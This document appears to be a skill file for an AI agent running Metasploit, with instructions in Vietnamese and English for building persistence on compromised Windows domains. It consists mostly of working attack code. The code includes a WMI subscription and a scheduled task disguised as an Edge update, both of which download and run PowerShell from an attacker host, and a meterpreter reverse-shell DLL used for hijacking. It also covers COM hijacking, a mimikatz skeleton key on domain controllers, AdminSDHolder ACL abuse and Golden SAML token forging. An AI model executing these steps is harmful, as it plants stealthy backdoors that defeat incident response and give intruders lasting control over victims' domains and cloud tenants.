---
name: persistence-advanced
description: "Invoke this skill after gaining SYSTEM/DA to establish deep persistence that survives reboots, AV scans, and incident response. Covers WMI event subscriptions (fileless), COM hijacking, DLL hijacking, scheduled task masquerading, Golden SAML (Azure AD), skeleton key DC backdoor, and adminSDHolder abuse."
---

# persistence-advanced: deep persistence — survive reboot + IR

## Chọn theo môi trường

```
Windows endpoint (không domain)  → Section A (WMI) + Section B (COM hijack)
Domain-joined endpoint            → Section C (DLL hijack) + Section D (sched task)
Domain Controller                 → Section E (Skeleton Key) + Section F (adminSDHolder)
Azure AD / hybrid                 → Section G (Golden SAML)
```

---

## A. WMI Event Subscription (fileless — survives AV)

**Concept**: WMI có thể trigger action khi event xảy ra (boot, login, timer...). Toàn bộ lưu trong WMI repository — không có file trên disk.

```bash
SESSION_ID="MSF_SESSION"

# Method 1: qua MSF post module
msf-exec "use post/windows/manage/persistence_exe; \
  set SESSION $SESSION_ID; \
  set STARTUP SCHEDULER; \
  run"

# Method 2: PowerShell WMI subscription (fileless)
# Trigger: mỗi khi Windows khởi động (5 giây sau boot)

WMI_PS1='
$FilterName  = "WindowsUpdate"
$ConsumerName = "WindowsUpdateClient"
$TimerName    = "WindowsUpdateTimer"

# Payload (PowerShell one-liner — AMSI bypass + stager)
$Cmd = "powershell -ep bypass -w hidden -c IEX(New-Object Net.WebClient).DownloadString('"'"'http://LHOST:8080/update.ps1'"'"')"

# 1. Event filter: trigger 5s after boot
$FilterQuery = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA '"'"'Win32_PerfFormattedData_PerfOS_System'"'"' AND TargetInstance.SystemUpTime >= 60 AND TargetInstance.SystemUpTime < 90"
$Filter = Set-WmiInstance -Namespace "root\subscription" -Class __EventFilter -Arguments @{
    Name = $FilterName; EventNameSpace = "root\cimv2"; QueryLanguage = "WQL"; Query = $FilterQuery
}

# 2. Event consumer: run command
$Consumer = Set-WmiInstance -Namespace "root\subscription" -Class CommandLineEventConsumer -Arguments @{
    Name = $ConsumerName; CommandLineTemplate = $Cmd
}

# 3. Bind filter → consumer
Set-WmiInstance -Namespace "root\subscription" -Class __FilterToConsumerBinding -Arguments @{
    Filter = $Filter; Consumer = $Consumer
}

Write-Host "[+] WMI persistence installed"
'

msf-exec "sessions -i $SESSION_ID -c \
  'powershell -ep bypass -c \"$WMI_PS1\"'"

# Cleanup (nếu cần xóa)
CLEANUP_PS1='
Get-WmiObject -Namespace root\subscription -Class __EventFilter | Where-Object {$_.Name -eq "WindowsUpdate"} | Remove-WmiObject
Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer | Where-Object {$_.Name -eq "WindowsUpdateClient"} | Remove-WmiObject
Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding | Remove-WmiObject
Write-Host "[+] WMI persistence removed"
'
```

---

## B. COM Hijacking (user-level, no admin needed)

**Concept**: Windows load COM objects theo registry key. User-level keys có thể override system-level. Đặt DLL độc vào path COM object sẽ được load.

```bash
SESSION_ID="MSF_SESSION"

# Bước 1: Tìm COM objects bị "miss" (system key nhưng không có user key)
FIND_COM_PS1='
# Check HKCU vs HKLM COM registration — tìm CLSIDs có HKLM nhưng không có HKCU
$InprocKeys = Get-ChildItem "HKLM:\Software\Classes\CLSID" -ErrorAction SilentlyContinue |
    Where-Object { $_.GetSubKeyNames() -contains "InprocServer32" }

$vulnerable = @()
foreach ($key in $InprocKeys) {
    $clsid = $key.PSChildName
    $hkcu = "HKCU:\Software\Classes\CLSID\$clsid\InprocServer32"
    if (-not (Test-Path $hkcu)) {
        $hklm_val = (Get-ItemProperty "$key\InprocServer32" -ErrorAction SilentlyContinue)."(default)"
        if ($hklm_val -and (Test-Path $hklm_val)) {
            $vulnerable += [PSCustomObject]@{CLSID=$clsid; DLL=$hklm_val}
        }
    }
}
$vulnerable | Select-Object -First 10 | Format-Table -AutoSize
'

msf-exec "sessions -i $SESSION_ID -c 'powershell -ep bypass -c \"$FIND_COM_PS1\"'"

# Bước 2: Hijack CLSID được load thường xuyên
# Common targets: {B196B286-BAB4-101A-B69C-00AA00341D07} (loads on Explorer start)
CLSID="{B196B286-BAB4-101A-B69C-00AA00341D07}"
MALICIOUS_DLL="C:\\Users\\Public\\update.dll"

HIJACK_PS1="
New-Item -Path 'HKCU:\Software\Classes\CLSID\\$CLSID\InprocServer32' -Force
Set-ItemProperty -Path 'HKCU:\Software\Classes\CLSID\\$CLSID\InprocServer32' -Name '(default)' -Value '$MALICIOUS_DLL'
Set-ItemProperty -Path 'HKCU:\Software\Classes\CLSID\\$CLSID\InprocServer32' -Name 'ThreadingModel' -Value 'Apartment'
"

msf-exec "sessions -i $SESSION_ID -c 'powershell -ep bypass -c \"$HIJACK_PS1\"'"
echo "[+] COM hijack set — DLL loaded next time Explorer/app uses $CLSID"
```

---

## C. DLL Hijacking

```bash
# Tìm missing DLLs được load bởi auto-start applications
# (dùng Procmon trên test machine để xác định trước)

# Common targets:
DLL_TARGETS=(
  "C:\\Program Files\\Common Files\\microsoft shared\\ClickToRun\\AppVIsvSubsystems64.dll"
  "C:\\Windows\\System32\\wbem\\wbemcomn.dll"  # thường thiếu
  "C:\\Program Files\\Windows Defender\\MsMpEng.dll"  # cẩn thận
)

SESSION_ID="MSF_SESSION"

# Generate DLL payload
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=$LHOST LPORT=$LPORT \
  -f dll \
  -o /workspace/payloads/hijack.dll

# Upload DLL vào path thiếu
msf-exec "sessions -i $SESSION_ID; \
  upload /workspace/payloads/hijack.dll 'C:\\Windows\\Temp\\hijack.dll'; \
  execute -f cmd.exe -a '/c copy C:\\Windows\\Temp\\hijack.dll C:\\TARGET_PATH\\target.dll'"
```

---

## D. Scheduled Task masquerade

```bash
SESSION_ID="MSF_SESSION"

# Tạo task giả dạng Windows Update (tên + path hợp lệ)
TASK_PS1='
$Action = New-ScheduledTaskAction `
    -Execute "powershell.exe" `
    -Argument "-ep bypass -w hidden -c IEX(New-Object Net.WebClient).DownloadString('"'"'http://LHOST:8080/update.ps1'"'"')"

$Trigger = New-ScheduledTaskTrigger -AtLogon  # hoặc -AtStartup / -Daily

$Settings = New-ScheduledTaskSettingsSet `
    -Hidden `
    -AllowStartIfOnBatteries `
    -DontStopIfGoingOnBatteries `
    -ExecutionTimeLimit 0

# Dùng tên/path giống Windows Update thật
Register-ScheduledTask `
    -TaskName "MicrosoftEdgeUpdateTaskMachineCore" `
    -TaskPath "\Microsoft\Windows\EdgeUpdate\" `
    -Action $Action `
    -Trigger $Trigger `
    -Settings $Settings `
    -RunLevel Highest `
    -Force
'

msf-exec "sessions -i $SESSION_ID -c 'powershell -ep bypass -c \"$TASK_PS1\"'"
```

---

## E. Skeleton Key (Domain Controller backdoor)

**Concept**: Inject vào lsass.exe trên DC → mọi domain account có thể login bằng password "mimikatz" mà không cần biết password thật.

```bash
# Cần: DA + session trên DC

DC_SESSION="MSF_SESSION_ON_DC"

msf-exec "sessions -i $DC_SESSION; \
  getsystem; \
  load kiwi; \
  kiwi_cmd 'privilege::debug'; \
  kiwi_cmd 'misc::skeleton'"

echo "[+] Skeleton key installed on DC"
echo "[+] Any domain user can now authenticate with password: mimikatz"
echo "[+] Original passwords still work too"
echo "[!] Skeleton key LOST on DC reboot — combine with other persistence"
```

---

## F. AdminSDHolder abuse (persistent DA rights)

**Concept**: AdminSDHolder là template ACL cho protected groups (DA, EA...). Nếu ta write vào AdminSDHolder, SDProp task (chạy mỗi 60 phút) sẽ propagate rights của ta đến tất cả protected accounts.

```bash
DC_IP="10.0.0.1"
DOMAIN="CORP.LOCAL"
DA_USER="administrator"
DA_PASS="DomainAdminPass!"
OUR_USER="lowpriv_user"  # user ta control → sẽ có quyền trên mọi DA object

# Thêm GenericAll vào AdminSDHolder cho user của ta
python3 - << 'EOF'
print("[*] AdminSDHolder persistence:")
print("    python3 -m impacket.examples.dacledit \\")
print("      -action 'write' \\")
print("      -rights 'FullControl' \\")
print("      -principal OUR_USER \\")
print("      -target-dn 'CN=AdminSDHolder,CN=System,DC=CORP,DC=LOCAL' \\")
print("      'CORP/administrator:DomainAdminPass!@DC_IP'")
print()
print("[*] After 60 min (or force SDProp):")
print("    OUR_USER has GenericAll on all DA/EA/Schema Admin accounts")
print("    → Can reset their passwords, add to groups, etc.")
print()
print("[*] Force SDProp immediately (via MSF DA session):")
print("    Invoke-SDPropagator -ShowProgress -timeoutSeconds 30")
EOF

# Force SDProp (nếu không muốn chờ 60 phút)
FORCE_PS1='
$RootDSE = [ADSI]"LDAP://RootDSE"
$FixUpDN = $RootDSE.dnshostname
$FixUp = [ADSI]"LDAP://CN=AdminSDHolder,CN=System,DC=CORP,DC=LOCAL"
$RootDSE = [ADSI]"LDAP://RootDSE"
$FixUp.psbase.InvokeSet("FixUpInheritedAces",$null)
Write-Host "[+] SDProp forced"
'
```

---

## G. Golden SAML (Azure AD / ADFS persistence)

**Concept**: Forge SAML token ký bởi ADFS private key. Cho phép đăng nhập vào bất kỳ Azure AD tenant nào federated với ADFS này, với bất kỳ identity, không cần password hay MFA.

```bash
# Cần: ADFS server access + private key

# Bước 1: Lấy ADFS private key (cần DA trên ADFS server)
ADFS_SESSION="MSF_SESSION_ON_ADFS"

msf-exec "sessions -i $ADFS_SESSION; \
  getsystem; \
  execute -f powershell.exe -a \"-ep bypass -c \
    Add-PsSnapin Microsoft.Adfs.PowerShell; \
    Export-AdfsDKMEncryptedValue -FilePath C:\\Windows\\Temp\\adfs.bin\" -i"

# Bước 2: Forge SAML token (dùng ADFSpoof)
python3 - << 'EOF'
print("[*] Golden SAML forge:")
print("    pip install adfs-spoof 2>/dev/null")
print()
print("    python3 ADFSpoof.py \\")
print("      -b ADFS_SERVER \\")
print("      -s SERVICE_PRINCIPAL \\")
print("      --assertionConsumerService 'https://login.microsoftonline.com/login.srf' \\")
print("      --nameid 'admin@targetcorp.com' \\")
print("      -c 'EncryptedPfxFile.pfx'")
print()
print("[+] Output: SAML assertion → paste into SAML response = access as any user")
EOF
```
